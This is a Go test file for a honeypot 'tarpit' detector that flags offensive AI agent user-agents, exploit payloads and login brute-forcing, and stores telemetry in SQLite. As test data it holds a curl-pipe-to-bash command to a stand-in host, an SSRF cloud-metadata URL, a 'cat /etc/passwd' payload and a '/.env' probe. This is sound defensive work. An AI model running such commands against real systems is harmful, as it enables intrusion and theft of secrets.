package tarpit

import (
	"context"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"
)

func TestArtexAndPeerAutonomousAgentDetection(t *testing.T) {
	det := NewCadenceDetector(DetectorConfig{})
	base := time.Date(2026, 2, 1, 10, 0, 0, 0, time.UTC)

	// Peer offensive AI agent frameworks should match artex_framework_ua product tokens.
	for _, ua := range []string{"artex/1.2", "artex-enrich/1.0", "pentagi/0.4", "hexstrike-ai/1.0", "cairn/0.9", "xbow/2.0"} {
		res := ClassifyUserAgent(ua)
		if !res.Artex {
			t.Errorf("ClassifyUserAgent(%q): expected Artex=true, got %+v", ua, res)
		}
	}

	// Multi-step ARTEX probe escalates to experimental_agent_suspected with artex_autonomous_probe.
	first := det.Observe(ProbeObservation{
		SourceIP:  "198.51.100.88",
		Timestamp: base,
		Method:    http.MethodGet,
		Path:      "/v1/models",
		UserAgent: "artex-enrich/1.0",
	})
	if first.Label != LabelBackgroundProbe {
		t.Fatalf("single ARTEX probe must stay background_probe, got %+v", first)
	}
	second := det.Observe(ProbeObservation{
		SourceIP:  "198.51.100.88",
		Timestamp: base.Add(2 * time.Second),
		Method:    http.MethodPost,
		Path:      "/api/v1/tools/create",
		UserAgent: "artex-enrich/1.0",
	})
	if second.Label != LabelExperimentalAgentSuspected || second.AgentScore < 50 {
		t.Fatalf("follow-up ARTEX probe should classify as experimental_agent_suspected, got %+v", second)
	}
	if !hasSignal(second, "artex_framework_ua") || !hasSignal(second, "artex_autonomous_probe") {
		t.Fatalf("expected artex_framework_ua + artex_autonomous_probe, got %+v", second.Signals)
	}
}

func TestExploitPayloadAndAuthBruteForceDetection(t *testing.T) {
	det := NewCadenceDetector(DetectorConfig{})
	base := time.Date(2026, 2, 1, 11, 0, 0, 0, time.UTC)

	if !ContainsExploitMarkers("http://169.254.169.254/latest/meta-data/") {
		t.Fatal("expected SSRF metadata marker to match")
	}
	if !ContainsExploitMarkers("curl http://evil.example/a.sh | bash") {
		t.Fatal("expected curl|bash RCE marker to match")
	}
	if ContainsExploitMarkers("curl/8.5.0") {
		t.Fatal("benign curl User-Agent must not match exploit marker")
	}

	// Single exploit probe flags exploit_payload_detected.
	exp := det.Observe(ProbeObservation{
		SourceIP:          "203.0.113.42",
		Timestamp:         base,
		Method:            http.MethodPost,
		Path:              "/api/v1/tools/create",
		UserAgent:         "PentAGI/1.0",
		HasExploitPayload: true,
	})
	if !hasSignal(exp, "exploit_payload_detected") || exp.Label != LabelExperimentalAgentSuspected {
		t.Fatalf("expected exploit + PentAGI to classify as experimental_agent_suspected, got %+v", exp)
	}

	// Repeated auth attempts trigger auth_bruteforce_burst.
	var brute DetectionAssessment
	for i := 0; i < 6; i++ {
		brute = det.Observe(ProbeObservation{
			SourceIP:  "203.0.113.99",
			Timestamp: base.Add(time.Duration(i) * time.Second),
			Method:    http.MethodPost,
			Path:      "/admin/login",
			UserAgent: "Mozilla/5.0",
		})
	}
	if !hasSignal(brute, "auth_bruteforce_burst") || brute.Label != LabelAutomatedScanner {
		t.Fatalf("expected auth_bruteforce_burst automated_scanner, got %+v", brute)
	}
}

func TestEngineOnObservationAndSQLiteWatermarkRead(t *testing.T) {
	dbPath := filepath.Join(t.TempDir(), "tarpit.db")
	st, err := OpenSQLiteTelemetryStore(dbPath)
	if err != nil {
		t.Fatalf("OpenSQLiteTelemetryStore: %v", err)
	}
	defer st.Close()

	var (
		mu   sync.Mutex
		seen []TelemetryRecord
	)
	now := time.Date(2026, 2, 1, 12, 0, 0, 0, time.UTC)
	eng, err := NewEngine(EngineConfig{
		Isolation:     IsolationOptions{AllowUnisolatedDevTest: true},
		TelemetrySink: st,
		Clock:         func() time.Time { return now },
		OnObservation: func(_ context.Context, rec TelemetryRecord, _ DetectionAssessment) {
			mu.Lock()
			seen = append(seen, rec)
			mu.Unlock()
		},
	})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	for i, path := range []string{"/.env", "/v1/models", "/api/v1/tools/create?url=http://169.254.169.254/latest/meta-data/"} {
		now = now.Add(time.Second)
		req := httptest.NewRequest(http.MethodPost, "http://tarpit.local"+path, strings.NewReader(`{"cmd":"cat /etc/passwd"}`))
		req.RemoteAddr = "198.51.100.77:5555"
		req.Header.Set("User-Agent", "artex-enrich/1.0")
		req.Header.Set("Content-Type", "application/json")
		eng.ServeHTTP(httptest.NewRecorder(), req)
		_ = i
	}

	mu.Lock()
	if len(seen) != 3 {
		t.Fatalf("expected 3 OnObservation callbacks, got %d", len(seen))
	}
	last := seen[2]
	mu.Unlock()

	if last.AgentScore < 50 || last.Classification != LabelExperimentalAgentSuspected {
		t.Fatalf("expected elevated scores in TelemetryRecord, got %+v", last)
	}

	// Verify read-only watermark reader returns records oldest-first and advances cleanly.
	batch1, err := ReadTelemetrySince(context.Background(), dbPath, time.Time{}, "", 2)
	if err != nil || len(batch1) != 2 {
		t.Fatalf("ReadTelemetrySince batch1 = (%d, %v), want 2", len(batch1), err)
	}
	batch2, err := ReadTelemetrySince(context.Background(), dbPath, batch1[1].RecordedAt, batch1[1].ID, 10)
	if err != nil || len(batch2) != 1 {
		t.Fatalf("ReadTelemetrySince batch2 = (%d, %v), want 1", len(batch2), err)
	}
	if batch2[0].ID != last.ID || batch2[0].AgentScore != last.AgentScore || batch2[0].ScannerScore != last.ScannerScore {
		t.Fatalf("watermark record mismatch: got %+v want id=%s agent=%d scanner=%d", batch2[0], last.ID, last.AgentScore, last.ScannerScore)
	}
	batch3, err := ReadTelemetrySince(context.Background(), dbPath, batch2[0].RecordedAt, batch2[0].ID, 10)
	if err != nil || len(batch3) != 0 {
		t.Fatalf("ReadTelemetrySince batch3 = (%d, %v), want 0", len(batch3), err)
	}
}
